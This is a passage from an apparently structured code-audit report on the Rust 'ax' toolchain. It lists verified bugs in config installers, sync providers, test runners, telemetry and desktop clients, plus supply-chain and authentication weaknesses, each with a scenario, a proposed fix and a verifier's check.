- **Verifier:** lib.rs:45-51 maps a read or parse failure to `{}`. index and policy are then missing, so changed=true and line 70 overwrites the file with only the scaffolds. ax-share write_share_at (config.rs:239-243) and write_ms_client_id_to_config (auth/microsoft.rs:74-77, not microsoft.rs as cited) use the same `.ok().and_then(from_str).unwrap_or_else(json!({}))` pattern and then write the result back. Unparsable user config is lost without any error.

#### I323. Codex config.toml is written with an unescaped Windows path and becomes invalid TOML

`crates/ax-installer/src/targets.rs:440` · important · correctness · effort S · **CONFIRMED**

- **Problem:** codex_ax_block interpolates ax_bin() straight into a TOML basic string. On Windows the path holds backslashes (`C:\Users\...`), and TOML reads them as escape sequences: `\U` needs 8 hex digits and `\a` is invalid. Hermes YAML (hermes_ax_block) is also unquoted.
- **Scenario:** On Windows, `ax install --target codex` writes `command = "C:\Users\gary\AppData\Local\ax\bin\ax.exe"`. Codex then refuses to start: `invalid unicode escape` while parsing ~/.codex/config.toml.
- **Fix:** Build the block with the toml crate (toml::Value / toml_edit), or at least use a TOML literal string ('...') or escape backslashes and quotes. Quote the YAML scalar the same way.
- **Verifier:** codex_ax_block (targets.rs:437-441) formats `command = "{bin}"` with no escaping. install_codex_mcp (line 751) passes ax_bin(), which is ax_command::current().path, an absolute OS path from PATH lookup or the running exe. On Windows that is `C:\Users\...\ax.exe`, and inside a TOML basic string `\U`/`\a` are invalid escapes, so the file stops parsing. The Hermes part is overstated: in YAML plain scalars backslashes are literal, and `C:\` is not a mapping indicator because no space follows the colon. The TOML defect is the real one.

#### I324. Hermes install/uninstall rewrites unrelated YAML: other MCP servers and platform_toolsets are deleted

`crates/ax-installer/src/targets.rs:457` · important · correctness · effort M · **CONFIRMED**

- **Problem:** replace_hermes_ax_block starts skipping at the top-level `mcp_servers:` key and drops every indented line under it, so all other servers go too. It also deletes every `platform_toolsets:`, `cli:` and `- mcp-ax` line anywhere in the file. uninstall_hermes_mcp (line 1292) drops every line in the whole file whose trimmed text starts with `command:`, `- serve`, `- --path`, or equals `enabled: true` / `timeout: 120`.
- **Scenario:** ~/.hermes/config.yaml has `mcp_servers:` with `github:` and `ax:` entries plus `platform_toolsets: cli: [mcp-github]`. Install leaves only the ax server and a toolset list with only mcp-ax. Uninstall strips `command:` and `enabled: true` from the github server and every other section, which leaves broken YAML.
- **Fix:** Parse the file with serde_yaml (serde_yaml::Value), set or remove only `mcp_servers.ax` and the `mcp-ax` entry in `platform_toolsets.cli`, and serialize it back. If the file cannot be parsed, report and leave it alone.
- **Verifier:** replace_hermes_ax_block (451-490): on a top-level 'mcp_servers:' it sets skip=true and drops every indented line until the next non-indented key, so the other servers are removed. Outside skip it drops every 'platform_toolsets:', 'cli:' and '- mcp-ax' line anywhere in the file. That leaves sibling toolset entries orphaned and then appends a fresh mcp_servers/platform_toolsets block. uninstall_hermes_mcp (1292-1305) filters every line in the whole file whose trimmed text starts with 'command:', '- serve', '- --mcp' or '- --path', or equals 'enabled: true', 'timeout: 120' or 'connect_timeout: 60'. That damages other servers and sections.

#### I325. Claude hook install/uninstall match user hooks by substring and rewrite or delete them

`crates/ax-installer/src/targets.rs:690` · important · correctness · effort S · **CONFIRMED**

- **Problem:** install_claude_hook treats any hook whose command contains the subcommand text (`stop-hook`, `prompt-hook`, `turn-hook start`) as a stale ax entry and overwrites its command. remove_claude_hook (line 717, via hook_group_matches) deletes the whole group when any hook in it contains that text, including the user's other hooks in the same group.
- **Scenario:** A user has `{"hooks":[{"command":"~/bin/notify-stop-hook.sh"},{"command":"say done"}]}` under Stop. `ax install` replaces notify-stop-hook.sh with `ax stop-hook`. `ax uninstall` removes the whole group, so `say done` is lost too.
- **Fix:** Recognise ax entries by structure: the first token resolves to an ax binary (basename `ax`/`ax.exe`), followed by the exact subcommand tokens. When removing, filter the inner `hooks` array and drop a group only if it becomes empty, as hooks::remove_marked already does.
- **Verifier:** install_claude_hook line 690 picks the first hook whose command `contains(hook_subcommand)` (e.g. 'stop-hook', 'prompt-hook') as a stale entry and overwrites its command with the ax hook, so '~/bin/notify-stop-hook.sh' would be replaced. remove_claude_hook line 717 drops a whole group when hook_group_matches finds any hook in it whose command contains the subcommand, so the user's other hooks in that group are deleted too.

#### I326. strip_json_comments mangles every non-ASCII character and the result is written back to Zed settings

`crates/ax-installer/src/targets.rs:1252` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The stripper walks bytes and pushes each one with `bytes[i] as char` (lines 1231, 1234, 1252). Each byte of a multi-byte UTF-8 sequence becomes a separate Latin-1 code point. install_zed_mcp writes the parsed value back, so the user's file is re-encoded as mojibake. Every comment in the file is also dropped permanently.
- **Scenario:** Zed settings.json has a comment and `"buffer_font_family": "Zed Mono — Nerd"`, or any accented path. After `ax install --target zed`, the value on disk becomes `Zed Mono â€” Nerd`, and all comments are gone.
- **Fix:** Copy byte ranges (`out.push_str(&input[start..i])`) or iterate over chars, never `u8 as char`. Better: use a JSONC-aware editor (for example jsonc-parser CST) and insert only the `context_servers.ax` entry, so comments and formatting are kept.
- **Verifier:** strip_json_comments (1221-1257) walks bytes and pushes `bytes[i] as char` at lines 1231, 1234 and 1252, so every byte of a multi-byte UTF-8 sequence becomes a separate U+0080..U+00FF char. read_json_lenient uses this output whenever the file contains '//' or '/*', and '//' also matches any URL such as https://. If parsing then succeeds, install_zed_mcp and uninstall_zed_mcp write the mojibake value back, and all comments are dropped.

#### I327. GitLab API push deletes remote shared memory (or the whole pack) whenever that content type is not selected locally

`crates/ax-share/src/providers/gitlab_api.rs:356` · important · correctness · effort S · **CONFIRMED**

- **Problem:** remote_contents always includes both `policy/shared/*` and `memory/shared.jsonl`, but local_files only holds what this machine exports. sync.rs leaves memory_path as None when content.memory=false, and pack_out is never created when rules and skills are both false. Every remote file missing locally gets a `delete` action.
- **Scenario:** A team shares memory, but one member leaves `content.memory=false` (the default). Their first Push commits `delete .ax/memory/shared.jsonl` and wipes the team's shared memory. A member with rules=false and skills=false deletes the entire shared pack.
- **Fix:** Only diff, and only delete, within the content types this push owns: compute remote_contents for policy/shared only when a pack was exported, and for memory only when a memory file was given. Never emit deletes for categories not being pushed.
- **Verifier:** push_gitlab_api (gitlab_api.rs:312-322) always loads both remote policy/shared/* and memory/shared.jsonl into remote_contents. local_files only holds what this machine exports: sync.rs push_to_remote (lines 115-131) skips export_pack when rules and skills are both false (so pack_out never exists and pack_dir.is_dir() is false), and passes memory_path=None when content.memory=false. config.rs:173 makes memory=false the default. Lines 356-365 then add a delete action for every remote key that is missing locally, so a default-config Push deletes the team's memory/shared.jsonl.

#### I328. OneDrive push addresses /me/drive, so pushing to a folder shared by someone else always fails; listings ignore paging

`crates/ax-share/src/providers/onedrive.rs:238` · important · correctness · effort M · **CONFIRMED**

- **Problem:** pull_onedrive_with_token resolves the share's driveId and uses /drives/{id}/items, but ensure_child_folder (line 238) and upload_file (line 315) hard-code /me/drive/items/{id}. An item id from another user's drive does not exist in the caller's own drive. ensure_child_folder also calls .json() without error_for_status. Both list_children and ensure_child_folder request $top=200 and never follow @odata.nextLink, so larger folders are silently cut short.
- **Scenario:** Teammate B pushes to the policy folder that teammate A shared through a SharePoint link. Every call returns 404 itemNotFound, which surfaces as a confusing JSON decode error. Pull silently misses rules once a folder holds more than 200 entries.
- **Fix:** Resolve the root once (driveId + itemId) and use /drives/{driveId}/items/... for every list, create and upload call. Call error_for_status before .json(). Loop over @odata.nextLink in the child listings.
- **Verifier:** Pull resolves drive_id and uses /drives/{drive_id}/items (list_children, lines 129-133). Push uses root.id from /shares/{id}/driveItem but then calls ensure_child_folder (line 238) and upload_file (line 315), and both hard-code /me/drive/items/{id}. An item in another user's drive cannot be addressed that way. ensure_child_folder calls .json() with no error_for_status (lines 239-247 and 267-276), so a 404 shows up as a decode error. list_children never follows @odata.nextLink. One small inaccuracy: ensure_child_folder does not pass $top=200, though it still reads only the first page.

#### I329. Explicit ship.git_roots entries deeper than one level are silently removed and the config persisted

`crates/ax-ship/src/git_root.rs:57` · important · correctness · effort S · **CONFIRMED**

- **Problem:** When explicit roots exist and discovery finds any depth-1 repo, `git_roots.retain(|r| existing.contains(r))` drops every configured root that is not an immediate child, then saves ship.toml. Discovered repos are also merged into git_roots even when the user configured only the single `git_root`, which changes what resolve_git_roots uses.
- **Scenario:** ship.toml has `git_roots = ["services/api", "services/web"]` and the workspace also has `tools/.git`. On the next ShipDaemon::new, git_roots becomes `["tools"]` and is written to disk, so the gate now diffs the wrong repository and the user's configuration is lost.
- **Fix:** Keep configured roots that still exist on disk (`workspace.join(r).join(".git").exists()`) and only add newly discovered ones. Do not merge into git_roots when the user set `git_root`. Persist only additions the user opted into.
- **Verifier:** In sync_discovered_git_roots (git_root.rs:55-68), when the workspace has no .git of its own and discovery finds any depth-1 repo, git_roots.retain(|r| existing.contains(r)) removes every configured entry that is not an immediate child name, such as services/api. Discovered repos are then pushed in and save_ship_config persists the result. The function is called from lib.rs:46/69 (ShipDaemon construction). If only git_root is set, has_explicit is true but git_roots is empty, so discovered repos get added. resolve_git_roots (line 112) then prefers git_roots over git_root.

#### I330. Auto-commit checkpoints are never reverted when the pipeline exits early on an error

`crates/ax-ship/src/pipeline.rs:139` · important · correctness · effort S · **CONFIRMED**

- **Problem:** Checkpoints are created at lines 96-119, but the later error paths return without calling resolve_auto_commit_outcome: the diff error (139), the base-ref early return (133), map_files_to_nodes / map_hunks_to_nodes `?` (165/169) and the TIA `?` (177). Those `?` paths also skip logger.finish, so the run log stays 'running'.
- **Scenario:** auto_commit.enabled = true and revert_on_fail = true. The DB query in map_hunks_to_nodes fails (locked database) or the base ref is missing. The user's uncommitted work is left as a commit 'ax: checkpoint' on their branch, although the gate never passed.
- **Fix:** Wrap the post-checkpoint part in an inner async block and handle its Result in one place. On Err (or any non-pass) with revert_on_fail, revert the checkpoints in reverse order, call logger.finish(false), then return the error. An RAII guard that reverts unless disarmed also works.
- **Verifier:** Checkpoints are created at pipeline.rs:96-119. resolve_auto_commit_outcome is called only at line 362. The diff error return (139) and the ? on map_files_to_nodes / map_hunks_to_nodes (165/169) and on affected_files_from_changes (177) all exit without reverting checkpoint_roots. The ? paths also skip logger.finish. The base-ref early return at 133 treats the run as passed (empty report), so a kept checkpoint is arguably intended there. The error paths do leave an unreverted 'ax: checkpoint' commit even when revert_on_fail is set.

#### I331. cargo runner passes several test names as positional args, which cargo rejects

`crates/ax-ship/src/runners.rs:75` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `cargo test name1 name2 -- --exact` is invalid: cargo test accepts only one TESTNAME positional, so with two or more impacted Rust tests cargo exits with 'unexpected argument'. run_family treats that as a test failure. configured_command (line 112) also builds `runner -- filter -- --exact`, which only fits cargo.
- **Scenario:** A change touches a function covered by two Rust tests. TIA returns both, cargo exits 1 before running anything, and the quality gate reports '2 test(s) failed' on every evaluate.
- **Fix:** Put the filters after `--`: `cargo test -- --exact name1 name2` (libtest accepts several filters). Add a unit test for family_command("cargo", [a, b]). Pass filters to the configured runner through a placeholder (for example `{filter}`) instead of hard-coding cargo syntax.
- **Verifier:** family_command (runners.rs:72-79) adds every impacted Rust test name as a separate positional arg before `-- --exact`. `cargo test` takes a single optional TESTNAME positional, so two or more names make cargo reject the argument list. run_family maps any non-success status to false, and pipeline.rs:195-208 then reports 'N test(s) failed'. runner_family sends every .rs test to the 'cargo' bucket, so one change that hits two Rust tests is enough. configured_command (line 112) always appends `-- <filter> -- --exact`, which only fits cargo-style runners.

#### I332. Queue truncation slices a String at a byte offset and can panic, poisoning the global telemetry mutex

`crates/ax-telemetry/src/lib.rs:392` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `existing[existing.len().saturating_sub(MAX_BUFFER_BYTES)..]` panics when the cut point falls inside a multi-byte UTF-8 character. Queue lines carry client names, command names and lifecycle props that can be non-ASCII. The panic happens while the global Mutex is held (persist_sync / finish_flush), which poisons it, and every later `telemetry().lock()` returns Err.
- **Scenario:** An MCP client reports clientInfo.name `Curseur — édition` and the queue grows past 256 KiB. The next persist_sync panics in the CLI or server thread, and telemetry stays broken for the rest of the process.
- **Fix:** Move the cut point forward to a char boundary (`while !existing.is_char_boundary(cut) { cut += 1 }`), or better, trim whole lines from the front. Recover poisoned locks with `lock().unwrap_or_else(|e| e.into_inner())`.
- **Verifier:** append_lines (telemetry lib.rs:391-392) slices `existing[existing.len().saturating_sub(MAX_BUFFER_BYTES)..]` at a raw byte offset. That panics when the offset falls inside a multi-byte character. serde_json::to_string writes non-ASCII as raw UTF-8, and client names and lifecycle props come from outside, so such characters can be in the queue. append_lines runs from persist_sync and finish_flush, both called on &mut Telemetry obtained through telemetry().lock() (flush_global, record_index_event and others). A panic there poisons the global std Mutex, and every later `if let Ok(..) = telemetry().lock()` silently fails. The queue passes 256 KiB when sends keep failing, for example offline.

#### I333. SIGINT is ignored before spawning, so children inherit SIG_IGN and Ctrl+C cannot stop them

`crates/ratatouille/src/run.rs:10` · important · correctness · effort S · **CONFIRMED**

- **Problem:** IgnoreSigint::install() runs before Command::spawn. On POSIX an ignored signal disposition survives fork and exec, so bash scripts, cargo and `ax web` start with SIGINT ignored. A non-interactive bash cannot even reset it. The comment claims the opposite ('so Ctrl+C stops the child').
- **Scenario:** In ratatouille, choose 'Rebuild local ax' (bash scripts/reinstall-cli.sh, then cargo build) and press Ctrl+C: nothing happens, and the user has to kill it from another terminal.
- **Fix:** Install the ignore after spawn returns (the child already has the default disposition), or reset SIGINT to SIG_DFL in the child with `CommandExt::pre_exec(|| { libc::signal(SIGINT, SIG_DFL); Ok(()) })`.
- **Verifier:** run.rs:10 calls IgnoreSigint::install(), which runs libc::signal(SIGINT, SIG_IGN), before Command::spawn at line 11. POSIX keeps an ignored disposition across fork and exec. Rust's std Command resets only SIGPIPE (and the signal mask), not SIGINT, so the child starts with SIGINT ignored. Non-interactive bash cannot trap or reset a signal that was ignored on entry, and cargo and other children inherit the same. Ctrl+C then reaches the whole group and is ignored everywhere. The comment at lines 38-39 says the opposite of what happens. The fix is to ignore SIGINT only in the parent, for example by resetting it to SIG_DFL in the child with pre_exec, or by installing a no-op handler rather than SIG_IGN, since handlers reset to default on exec.

#### I334. The single 120 s total timeout cuts SSE streams and long POSTs such as LSP enrich

`crates/ax-desktop-client/src/api/client.rs:24` · important · reliability · effort S · **CONFIRMED**

- **Problem:** The blocking reqwest Client has `.timeout(120s)`, which covers the whole request including reading the body. It is shared by the SSE streams (graph, ship events, MCP trace) and by lsp_enrich. The unresolved page itself warns that a first enrich takes 1–3 minutes.
- **Scenario:** Run enrich on a large Rust workspace. After 120 s the POST fails with a timeout error even though the server keeps working. The trace and ship feeds also drop and reconnect every two minutes, and the graph stream fails on a slow recompute.
- **Fix:** Use a separate client (or per-request `.timeout`) without a total timeout for SSE, with connect_timeout plus read-idle detection. Give lsp_enrich and other long commands a much longer per-request timeout.
- **Verifier:** client.rs:23-26 builds one blocking reqwest Client with .timeout(120s). For the blocking client this timeout covers the whole request, through reading the full body. The same client is used by stream_graph_inner (client.rs:235), stream_ship_events (384), stream_mcp_trace (465) and lsp_enrich (198, through post_json). unresolved.rs:200 tells the user a first enrich can take 1-3 minutes, so it can hit the limit. The trace and ship loops reconnect after the cut (sleep, then continue). The graph stream has no retry, so on a slow stream it sends an error instead.

#### I335. Trace and ship SSE streams start at app launch and fill unbounded channels while their pages are not shown

`crates/ax-desktop-client/src/pages/logging.rs:29` · important · reliability · effort S · **CONFIRMED**

- **Problem:** LoggingPage::new and ShipPage::new start the SSE threads immediately. The receivers are drained only inside ui(), which runs only while that page is selected. mpsc::channel is unbounded, and the 20k-entry cap applies only after ingest. LoggingPage::new also calls mcp_trace_path() synchronously while the window is being built.
- **Scenario:** The user leaves the desktop app on the Graph page for a day while agents generate verbose MCP traces. Every line queues in memory and process RSS keeps growing. Opening Logging then stalls one frame on draining hundreds of thousands of events.
- **Fix:** Use mpsc::sync_channel with a bound (dropping or coalescing on full), or drain both receivers every frame in DesktopApp::update regardless of the current page. Start the streams lazily, and move mcp_trace_path into spawn_fetch.
- **Verifier:** app.rs:62-63 builds LoggingPage::new and ShipPage::new in DesktopApp::new. That starts stream_mcp_trace and stream_ship_events right away (client.rs:461, 379), and both use an unbounded mpsc::channel. The receivers are drained only in LoggingPage::poll (called from ui(), logging.rs:54) and ShipPage::poll_events. app.rs:180-197 calls ui() only for the selected page. The 20_000-entry cap at logging.rs:244 applies after ingest, so while another page is shown every SSE event queues in memory. LoggingPage::new also calls client.mcp_trace_path() synchronously at logging.rs:32, before bootstrap runs.

#### I336. git clone/pull runs blocking inside an async fn, with no timeout and with credential prompts enabled

`crates/ax-docs-catalog/src/lib.rs:354` · important · reliability · effort S · **CONFIRMED**

- **Problem:** sync_catalog is async, but sync_wiki_repo calls std::process::Command::status()/output() directly on the runtime thread. There is no timeout, and stdin and the terminal prompt are inherited. When git asks for credentials or the network stalls, the call never returns.
- **Scenario:** The command is started from ax-web or MCP (no TTY) for a private wiki remote with no cached credentials. git waits for a username forever and the tokio worker thread is blocked for good.
- **Fix:** Use tokio::process::Command (or spawn_blocking) with tokio::time::timeout, set GIT_TERMINAL_PROMPT=0 and stdin(Stdio::null()), and kill the child on timeout.
- **Verifier:** sync_catalog is `pub async fn` (lib.rs:74) and calls sync_wiki_repo synchronously (lib.rs:100). That function uses std::process::Command .status()/.output() (lines 341-358) with no timeout, no GIT_TERMINAL_PROMPT=0 (none set anywhere in crates) and inherited stdin. The ax-web handle_sync (ax-web/src/docs_catalog.rs:41-55) awaits it directly on the runtime while holding hub.read(). No spawn_blocking is used. A credential prompt or stalled network blocks that worker, and the hub read lock, indefinitely.

#### I337. sync_project deletes and reinserts a project's rows without a transaction, one autocommit per row

`crates/ax-global-db/src/sync/mod.rs:63` · important · reliability · effort M · **CONFIRMED**

- **Problem:** The project's global_nodes, documents and edges are deleted, then reinserted with one INSERT per row, each committed on its own. rebuild_shared_knowledge also deletes and rebuilds shared_knowledge and cross_project_refs outside a transaction. On this repository (about 16k nodes and 66k edges) that is about 80k separate commits.
- **Scenario:** A sync fails halfway (busy timeout, disk full, or Ctrl-C). The global graph for that project is left empty or partial, and readers such as graph_slice and the shared-knowledge view see an empty or half-built table during every sync. Each sync also takes minutes of fsyncs.
- **Fix:** Run the delete and all inserts in one `BEGIN IMMEDIATE` transaction (or batched multi-row INSERTs inside one), including rebuild_shared_knowledge, and commit once.
- **Verifier:** sync/mod.rs:63-74 deletes global_nodes, global_documents and global_edges for the project with autocommit statements. Lines 103-158 then insert one row per execute(global), with no pool.begin() anywhere in the file. rebuild_shared_knowledge (line 351) does DELETE FROM shared_knowledge / cross_project_refs and reinserts, also outside a transaction. Any `?` error halfway through leaves the project's global rows partial or empty, and concurrent readers see the intermediate state. The per-row commits make a large sync slow.

#### I338. Process plugins can deadlock or hang indexing forever; wasm plugins are unbounded and recompiled per file

`crates/ax-plugins/src/host.rs:131` · important · reliability · effort M · **CONFIRMED**

- **Problem:** run_plugin writes the whole stdin payload before reading stdout/stderr, and wait_with_output has no timeout. A plugin that writes more than the pipe buffer (64 KiB) to stdout or stderr before it has read all its input deadlocks both processes. A hung plugin blocks the index run forever. In wasm_host.rs:22 a new Engine is built and the Module compiled for every file, there is no fuel or epoch limit, and `vec![0u8; out_len]` allocates whatever length the guest returns (up to 4 GiB).
- **Scenario:** A plugin that logs progress to stderr, or echoes the input, gets a 200 KB source file: ax index hangs with no error. A wasm guest that loops forever, or returns out_len=0xFFFFFFFF, hangs the indexer or aborts it on OOM.
- **Fix:** Write stdin from a separate thread (or use tokio::process with concurrent read), apply a per-file timeout, and kill the child when it expires. For wasm, build the Engine and Module once per plugin and cache them in PluginHost, enable fuel or epoch interruption, and cap out_len (for example at 16 MiB) before allocating.
- **Verifier:** host.rs:130-138 writes the whole JSON payload to stdin with write_all before wait_with_output drains stdout/stderr, and nothing sets a timeout. A child that fills the stdout or stderr pipe before it has read all its stdin blocks, and the parent blocks in write_all: a classic deadlock. A hung child blocks the run forever. wasm_host.rs:22-23 builds a new Engine and compiles the Module on every call. No fuel or epoch interruption is configured, and line 55 allocates out_len (up to 4 GiB) taken from the guest. The wasm part needs the optional plugins-wasm feature (off by default).

#### I339. Git watcher can re-trigger itself endlessly, runs full evaluations inline, and leaks its watcher

`crates/ax-ship/src/git_watcher.rs:61` · important · reliability · effort M · **PLAUSIBLE**

- **Problem:** Every change to .git/index or .git/refs starts a full evaluate_project (index, diff, tests, Sonar) inline in the receive loop. The evaluation itself touches those paths: auto-commit commits, and git status/diff refresh the index. The debounce only drops events in the 300 ms after a trigger, so events queued during a long run start another run as soon as it ends. std::mem::forget(watcher) means a second run_watch adds another watcher that is never stopped. evaluate_project builds a new ShipDaemon, so the watching daemon's `state` is never updated.
- **Scenario:** With auto_commit enabled, or when git refreshes a racily-clean index, `ax ship --watch` evaluates again and again with no user change, running Sonar scans back to back and using CPU without end.
- **Fix:** Use trailing-edge debouncing (wait until quiet, then run once), coalesce events while a run is in progress (one pending flag), and ignore events caused by ax's own git commands. Keep the watcher in the daemon (Arc) instead of forgetting it, and run evaluation through the existing daemon so ShipState is updated.
- **Verifier:** Confirmed parts: git_watcher.rs:47 calls std::mem::forget(watcher). ax-web workspace_state.rs:258-270 starts run_watch for each workspace state, so each workspace switch leaks a live watcher and its detached receive loop (aborting watch_task does not stop the inner tokio::spawn). evaluate_project (lib.rs:131) builds a fresh ShipDaemon, so the watching daemon's `state` and bus progress are never updated. The debounce timestamp is set before the long evaluate_project await, so any event queued during a run starts a new run right after it ends. Not established: an endless loop. With auto_commit, one commit causes at least one redundant re-run, but a second run with a clean tree does not clearly write .git/index or refs again.

#### I340. Impacted tests run synchronously inside the async pipeline with no timeout

`crates/ax-ship/src/pipeline.rs:195` · important · reliability · effort S · **CONFIRMED**

- **Problem:** run_impacted_tests spawns cargo/pytest/npx/go with Command::status() directly on the async task. That blocks a tokio worker thread for the whole test run, which can take minutes. A hanging test hangs the evaluate, and with it the ax web Command Center request and the watcher loop, forever.
- **Scenario:** ax web runs Evaluate. A jest test waits on a network call that never answers. The tokio worker stays blocked, SSE progress and other requests on that worker stall, and the gate never finishes.
- **Fix:** Run the test step through tokio::task::spawn_blocking (as the Sonar scan already does), or use tokio::process::Command with a configurable timeout (quality_gate.tests.timeout_secs) that kills the process group when it expires.
- **Verifier:** pipeline.rs:195 calls run_impacted_tests synchronously inside async run_evaluate. That calls Command::status() (runners.rs:65) with no spawn_blocking and no timeout. In ax web, handle_ship_command (ax-web/src/ship.rs:223) runs daemon.evaluate() in tokio::spawn, so the blocked call ties up a worker thread. The `evaluating` flag only resets when evaluate returns, so a hanging test leaves it true forever and every later Evaluate is refused with 'evaluate already running'. One part is overstated: the HTTP request itself returns at once, and on a multi-thread runtime other workers keep serving, so SSE stalls only partly. The missing timeout and the blocking call are real.

#### I341. An empty node result triggers a new HTTP request on every frame

`crates/ax-desktop-client/src/pages/nodes.rs:75` · important · performance · effort S · **CONFIRMED**

- **Problem:** `if self.nodes.is_empty() && self.pending.is_none() && self.err.is_none() { self.reload(ctx) }` fires again as soon as a successful empty page arrives. The app repaints at least every 100 ms, so this becomes a steady request loop.
- **Scenario:** Type a symbol filter that matches nothing, or open a project with no nodes. The desktop sends about 10 GET /api/nodes requests per second for as long as the page stays open.
- **Fix:** Track a `loaded` flag like the other pages do (set it on Ok and on Err) and reload only when `!loaded` or `dirty`.
- **Verifier:** nodes.rs:75-77 calls reload() whenever nodes is empty, pending is None and err is None. On an Ok result with an empty Vec, poll (nodes.rs:176-181) sets nodes to empty, err to None and pending to None. So the next frame starts another fetch. app.rs:124 requests a repaint every 100 ms, which gives a steady loop of about 10 GET /api/nodes per second (with one request in flight at a time) while the page is open and the filter matches nothing or the index is empty.

#### I342. Every authenticated request runs three write statements on global.db, keyed by a shared 32-bit prefix

`crates/ax-global-db/src/access.rs:713` · important · performance · effort M · **PLAUSIBLE**

- **Problem:** authenticate_client_token updates client_credentials.last_used_at, clients.last_seen_at and team_members.last_active_at, each in its own autocommit write, for every request. This serializes all API traffic on SQLite's single writer lock. A busy-timeout error turns into an authentication error. The first update matches on token_prefix ('axc_' plus 8 hex characters), not on the credential id, so it can touch other credentials that share the prefix. authenticate_node_token (line 1019) has the same pattern.
- **Scenario:** A team of agents makes bursts of MCP calls while a policy save or project sync holds the write lock. Authentication calls queue behind it and some fail with "database is locked", which shows up as failed requests.
- **Fix:** Select cc.id in the auth query and update by id. Throttle the touch updates (for example only when last_used_at is older than 60 s, checked in the WHERE clause), and combine them in one transaction or move them to a background batch.
- **Verifier:** The mechanism is real. access.rs:713-726 runs three separate autocommit UPDATEs after every successful lookup, and the first matches only on token_prefix (12 chars, i.e. 'axc_' plus 8 hex; see lines 450/646). Nothing enforces a unique prefix. Callers (ax-mcp remote/server.rs:308 `.ok().flatten()`, ax-web access_api.rs:46 `_ =>`) turn any DB error into 401. However, ax_db::busy_timeout defaults to 180s (ax-db/src/lib.rs:28-35), and sync_project's per-row autocommits release the lock between rows. So in practice the queued requests mostly get slower instead of failing with 'database is locked'. A prefix collision (32 bits) only touches last_used_at. The node path at line 1020 has the same pattern.


### Installers, scripts, CI, site (11)

#### I343. Release pipeline with write and publish permissions uses third-party actions pinned to mutable tags

`.github/workflows/release.yml:118` · important · security · effort S · **CONFIRMED**

- **Problem:** release.yml runs with contents: write, pages: write, id-token: write and packages: write. It uses dtolnay/rust-toolchain@stable, Swatinem/rust-cache@v2, softprops/action-gh-release@v3, docker/setup-qemu-action@v3, docker/setup-buildx-action@v3, docker/login-action@v3 and docker/build-push-action@v6, all referenced by branch or tag rather than commit SHA. dependency-monitor.yml (rustsec/audit-check@v2.0.0, with issues: write) and dependency-autofix.yml (contents and pull-requests write, plus a PAT) do the same. Whoever can move a tag can run code that has the release token and the ghcr push credential.
- **Scenario:** An upstream maintainer account or tag is compromised, for example by re-pointing softprops/action-gh-release v3. The next release run then executes the new action code with GITHUB_TOKEN contents: write and can replace release assets or SHA256SUMS before `gh release edit --draft=false`, or push a poisoned ghcr.io/.../ax-slim:latest image.
- **Fix:** Pin every third-party action to a full commit SHA, with the version in a trailing comment, and let Dependabot's github-actions ecosystem update them. Keep job-level permissions minimal: move packages: write and id-token: write to the jobs that need them and set contents: read elsewhere.
- **Verifier:** release.yml sets contents: write, pages: write and id-token: write at lines 11-15, and packages: write at line 326. It uses dtolnay/rust-toolchain@stable (118, 222), Swatinem/rust-cache@v2, softprops/action-gh-release@v3 (282) and docker/*@v3/v6 (353-389), all by tag or branch rather than commit SHA. dependency-monitor.yml:35 uses rustsec/audit-check@v2.0.0. One correction: dependency-autofix.yml uses only first-party actions/* (checkout, setup-node, setup-python), so it has no third-party tag-pinned action. Those first-party actions are still tag-pinned.

#### I344. The main installers never check the checksum of the archive they download

`install.sh:391` · important · security · effort S · **CONFIRMED**

- **Problem:** install.sh (lines 391-407) and install.ps1 (lines 404-423) download ax-<target>.tar.gz or .zip from GitHub, falling back to the getax.wenneker.io mirror, then extract it straight into ~/.ax/current and copy it over every ax on PATH and into ~/.cargo/bin. They do not check it against SHA256SUMS. The release publishes SHA256SUMS, and install-slim.sh and install-admin.sh/.ps1 already verify it. The full installer, the one most people run, is the only one that skips the check. ax-ship.yml also pipes this script into bash on CI.
- **Scenario:** A corrupted or tampered file on the mirror (DOWNLOAD_BASE, which AX_DOWNLOAD_BASE can override), or a truncated response that still passes `curl -f`, is extracted and installed into every ax location on the machine. The only check that follows is `ax version` containing the version string.
- **Fix:** Download $tag/SHA256SUMS from GitHub, using the same code as install-slim.sh lines 179-183 and install-admin.ps1 lines 137-146. Compare it with the archive before stop_ax_processes and extraction, and fail when the entry is missing or does not match. Fetch SHA256SUMS from GitHub even when the archive came from the mirror.
- **Verifier:** install.sh lines 391-407 curl the tarball from GitHub, then from the $DOWNLOAD_BASE mirror, and tar -xzf it straight into $INSTALL_DIR/current. install.ps1 lines 404-423 do the same with Invoke-WebRequest and Expand-Archive. Grep finds no sha256 or checksum in either script. The only later check is confirm_ax_install, a version string check.

#### I345. The ax-admin web UI lockfile (and the IDE extension lockfile) is outside every dependency policy

`scripts/check_dependency_age.py:107` · important · security · effort S · **CONFIRMED**

- **Problem:** NPM_LOCKFILES lists site, telemetry-worker and crates/ax-web/web-ui only. crates/ax-admin/web-ui/package-lock.json exists, is installed with `npm ci` in ci.yml line 105 and release.yml line 232, and its bundle ships inside the ax-admin release binaries. Yet it is not covered by the 7-day release-age check, the OSV advisory check (check_dependency_advisories.py imports the same list), the dependency-monitor npm audit matrix, or the dependency-autofix matrix and lcm_autofix choices. ide/vscode/package-lock.json, built by build-ide-plugins.sh and embedded in ax-installer, is not covered either.
- **Scenario:** A PR bumps a dependency in crates/ax-admin/web-ui to a release published an hour ago, or to one with a known OSV advisory. dependency-policy.yml passes, and the compromised package is bundled into the next ax-admin release.
- **Fix:** Add crates/ax-admin/web-ui/package-lock.json and ide/vscode/package-lock.json to NPM_LOCKFILES, to the dependency-monitor and dependency-autofix matrices, and to lcm_autofix.py --project choices. Better still, find lockfiles with `git ls-files '**/package-lock.json'` so a new UI cannot be left out silently.
- **Verifier:** scripts/check_dependency_age.py lines 107-111: NPM_LOCKFILES lists site, telemetry-worker and crates/ax-web/web-ui only. check_dependency_advisories.py imports and iterates that same tuple (lines 14 and 21). Both crates/ax-admin/web-ui/package-lock.json and ide/vscode/package-lock.json exist. The ax-admin UI is installed in ci.yml (97-104) and release.yml (231). The ide/vscode lockfile is installed with npm ci by scripts/build-ide-plugins.sh:10-11. The dependency-monitor and dependency-autofix matrices list only site, telemetry and command-center (crates/ax-web/web-ui).

#### I346. Admin login has no brute-force limit and uses a non-constant-time password compare

`site/netlify/functions/admin-auth.ts:41` · important · security · effort M · **CONFIRMED** (also reported in security)

